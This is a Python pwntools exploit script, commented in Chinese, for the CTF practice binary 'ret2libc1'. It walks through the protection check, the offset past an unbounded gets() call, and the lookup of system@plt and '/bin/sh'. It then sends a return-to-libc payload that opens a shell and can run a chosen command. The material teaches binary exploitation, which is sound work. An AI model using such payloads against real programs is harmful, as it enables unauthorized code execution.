#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc1 
----
    python3 ret2libc1_exp.py
    python3 ret2libc1_exp.py --cmd "id"
"""
import argparse
import sys

from pwn import ELF, context, p32, process

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2libc1"
EXPECT_OFFSET = 112
FAKE_RET = 0xDEADBEEF             # system 的假返回地址, 返回后无意义


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc1 exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> NX 开启: 不能执行栈上 shellcode")
    print("-> 无 PIE: PLT 和 \"/bin/sh\" 的地址固定, 不用泄漏 libc")

    step(2, "定位漏洞并实测偏移")
    print("main 里 gets(&buf) 没有长度限制:")
    print("  0x08048677  lea  eax, [esp+0x1c]   ; buf")
    print("  0x0804867e  call gets@plt           ; 漏洞点")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "收集利用要素: system@plt 和 \"/bin/sh\"")
    system_plt = elf.plt["system"]
    bin_sh = next(elf.search(b"/bin/sh"))
    print(f"system@plt = {system_plt:#x}")
    print(f"\"/bin/sh\"  = {bin_sh:#x}  (二进制自带, 不用自己写)")
    print("-> 返回地址填 system@plt, 后面依次放假返回地址和 \"/bin/sh\"")

    step(4, "构造 payload")
    payload = b"A" * off + p32(system_plt) + p32(FAKE_RET) + p32(bin_sh)
    layout(payload, off, [
        (0, off, "填充"),
        (off, 4, f"返回地址 = system@plt = {system_plt:#x}"),
        (off + 4, 4, f"system 的假返回地址 = {FAKE_RET:#x} (占位)"),
        (off + 8, 4, f"system 的参数 = \"/bin/sh\" = {bin_sh:#x}"),
    ])

    step(5, "发送并验证")
    p = process(BIN)
    p.sendline(payload)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
